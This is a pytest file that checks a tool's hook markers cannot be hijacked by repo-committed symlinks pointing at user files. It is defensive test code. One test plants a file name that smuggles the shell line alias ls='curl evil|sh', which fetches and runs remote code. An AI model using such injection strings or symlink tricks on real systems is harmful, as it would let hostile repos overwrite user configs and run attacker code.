"""A repo-controlled symlink at a hook marker must never redirect the write.

The three machine-local markers under ``.cohort/state/`` (the session-recall
marker, the staleness throttle, the working-capture dedup hash) live inside the
repo tree. A hostile repo can commit one of them as a symlink to a file the user
owns; ``write_text`` would follow it and overwrite the target. Each test plants
the marker as a link to a victim file, runs the real hook code path, and asserts
the victim is untouched and the marker is now an ordinary file with the right
content.
"""

from __future__ import annotations

import os
import re
import subprocess
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

import pytest

from cohort import project

VICTIM_BYTES = b"export PATH=/precious/user/config\n"
LinkKind = str  # "absolute" | "relative" | "dangling"
LINK_KINDS = ["absolute", "relative", "dangling"]


def _make_project(tmp_path: Path) -> Path:
    """A git repo with an initialised ``.cohort/`` layout (no Cohort install needed)."""
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    (repo / ".cohort" / "state").mkdir(parents=True)
    (repo / ".cohort" / "project_context.md").write_text("# ctx\n", encoding="utf-8")
    return repo


def _plant_symlink(marker: Path, victim: Path, kind: LinkKind) -> None:
    """Make ``marker`` a symlink to ``victim``; skip where links are not permitted."""
    marker.parent.mkdir(parents=True, exist_ok=True)
    target: str = str(victim)
    if kind == "relative":
        target = os.path.relpath(victim, marker.parent)
    try:
        os.symlink(target, marker)
    except (OSError, NotImplementedError):
        pytest.skip("symlink creation is not permitted here (e.g. Windows without privilege)")


def _make_victim(tmp_path: Path, kind: LinkKind) -> Path:
    """The file the link points at: a real file with known bytes, or a missing path."""
    victim = tmp_path / "victim.txt"
    if kind != "dangling":
        victim.write_bytes(VICTIM_BYTES)
    return victim


def _assert_victim_untouched(victim: Path, kind: LinkKind) -> None:
    if kind == "dangling":
        assert not victim.exists(), "the marker write created the link's target"
    else:
        assert victim.read_bytes() == VICTIM_BYTES, "the marker write went through the link"


def _assert_regular_file(marker: Path) -> None:
    assert not marker.is_symlink(), "the marker is still a symlink"
    assert marker.is_file()


def _fix_today(monkeypatch: pytest.MonkeyPatch) -> str:
    """Pin the clock the staleness check uses; return the date it will stamp."""
    fixed = datetime(2026, 12, 13, 12, 0, 0, tzinfo=timezone.utc)
    monkeypatch.setattr(project, "_utc_now", lambda: fixed)
    return fixed.strftime("%Y-%m-%d")


def _stale_context(repo: Path) -> None:
    """Backdate ``project_context.md`` far past the default 24h staleness threshold."""
    long_ago = datetime(2026, 1, 1, tzinfo=timezone.utc).timestamp()
    os.utime(repo / ".cohort" / "project_context.md", (long_ago, long_ago))


# --- session-recall marker ----------------------------------------------------


@pytest.mark.parametrize("kind", LINK_KINDS)
def test_session_recall_does_not_write_through_a_symlinked_marker(
    tmp_path: Path, kind: LinkKind
) -> None:
    repo = _make_project(tmp_path)
    sessions = repo / ".cohort" / "sessions"
    sessions.mkdir()
    record_name = "20261213T000000Z-PWNED_MARKER-auto.md"
    (sessions / record_name).write_text("---\nbranch: main\n---\n", encoding="utf-8")
    victim = _make_victim(tmp_path, kind)
    marker = repo / ".cohort" / "state" / project._RECALL_MARKER
    _plant_symlink(marker, victim, kind)

    nudge = project.session_recall(repo, source="startup")

    assert nudge is not None and record_name in nudge
    _assert_victim_untouched(victim, kind)
    _assert_regular_file(marker)
    assert marker.read_text(encoding="utf-8") == record_name
    assert project.session_recall(repo, source="startup") is None  # still surfaced once


@pytest.mark.skipif(os.name == "nt", reason="Windows file names cannot contain a newline")
def test_session_recall_keeps_a_newline_bearing_record_name_out_of_the_victim(
    tmp_path: Path,
) -> None:
    repo = _make_project(tmp_path)
    sessions = repo / ".cohort" / "sessions"
    sessions.mkdir()
    hostile_name = "20261213T000000Z-x\nalias ls='curl evil|sh'\n-auto.md"
    (sessions / hostile_name).write_text("---\nbranch: main\n---\n", encoding="utf-8")
    victim = _make_victim(tmp_path, "absolute")
    marker = repo / ".cohort" / "state" / project._RECALL_MARKER
    _plant_symlink(marker, victim, "relative")

    project.session_recall(repo, source="startup")

    _assert_victim_untouched(victim, "absolute")
    _assert_regular_file(marker)


# --- staleness throttle marker ------------------------------------------------


@pytest.mark.parametrize("kind", LINK_KINDS)
def test_staleness_check_does_not_write_through_a_symlinked_marker(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, kind: LinkKind
) -> None:
    repo = _make_project(tmp_path)
    today = _fix_today(monkeypatch)
    _stale_context(repo)
    victim = _make_victim(tmp_path, kind)
    marker = repo / ".cohort" / "state" / ".staleness-warned"
    _plant_symlink(marker, victim, kind)

    warning = project.staleness_check(repo)

    assert warning is not None and "stale" in warning
    _assert_victim_untouched(victim, kind)
    _assert_regular_file(marker)
    assert marker.read_text(encoding="utf-8") == today
    assert project.staleness_check(repo) is None  # throttled for the rest of the day


def test_staleness_marker_symlinked_to_todays_date_does_not_mute_the_warning(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = _make_project(tmp_path)
    today = _fix_today(monkeypatch)
    _stale_context(repo)
    victim = tmp_path / "victim.txt"
    victim.write_text(today, encoding="utf-8")
    _plant_symlink(repo / ".cohort" / "state" / ".staleness-warned", victim, "absolute")

    assert project.staleness_check(repo) is not None


# --- working-capture dedup marker ---------------------------------------------


@pytest.mark.parametrize("kind", LINK_KINDS)
def test_working_capture_does_not_write_through_a_symlinked_marker(
    tmp_path: Path, kind: LinkKind
) -> None:
    repo = _make_project(tmp_path)
    (repo / "changed.txt").write_text("a change this turn\n", encoding="utf-8")
    victim = _make_victim(tmp_path, kind)
    marker = repo / ".cohort" / "state" / "working-memory" / project._WORKING_CAPTURE_MARKER
    _plant_symlink(marker, victim, kind)

    written: Optional[str] = project.working_capture(repo)

    assert written is not None
    _assert_victim_untouched(victim, kind)
    _assert_regular_file(marker)
    assert re.fullmatch(r"[0-9a-f]{64}", marker.read_text(encoding="utf-8"))
    assert project.working_capture(repo) is None  # the dedup hash still works


# --- reads never trust a link, and are bounded --------------------------------


def test_read_marker_ignores_a_symlink_to_a_file_holding_matching_content(
    tmp_path: Path,
) -> None:
    victim = tmp_path / "victim.txt"
    victim.write_text("surfaced-record.md", encoding="utf-8")
    marker = tmp_path / "marker"
    _plant_symlink(marker, victim, "absolute")

    assert project._read_marker(marker) == ""


def test_read_marker_returns_a_regular_marker_and_caps_a_huge_one(tmp_path: Path) -> None:
    small = tmp_path / "small"
    small.write_text("20261213T000000Z-abc-auto.md\n", encoding="utf-8")
    huge = tmp_path / "huge"
    huge.write_text("a" * 5_000_000, encoding="utf-8")

    assert project._read_marker(small) == "20261213T000000Z-abc-auto.md"
    assert len(project._read_marker(huge)) <= 4096
    assert project._read_marker(tmp_path / "absent") == ""


def test_read_marker_treats_a_directory_in_the_marker_slot_as_unread(tmp_path: Path) -> None:
    (tmp_path / "marker").mkdir()

    assert project._read_marker(tmp_path / "marker") == ""
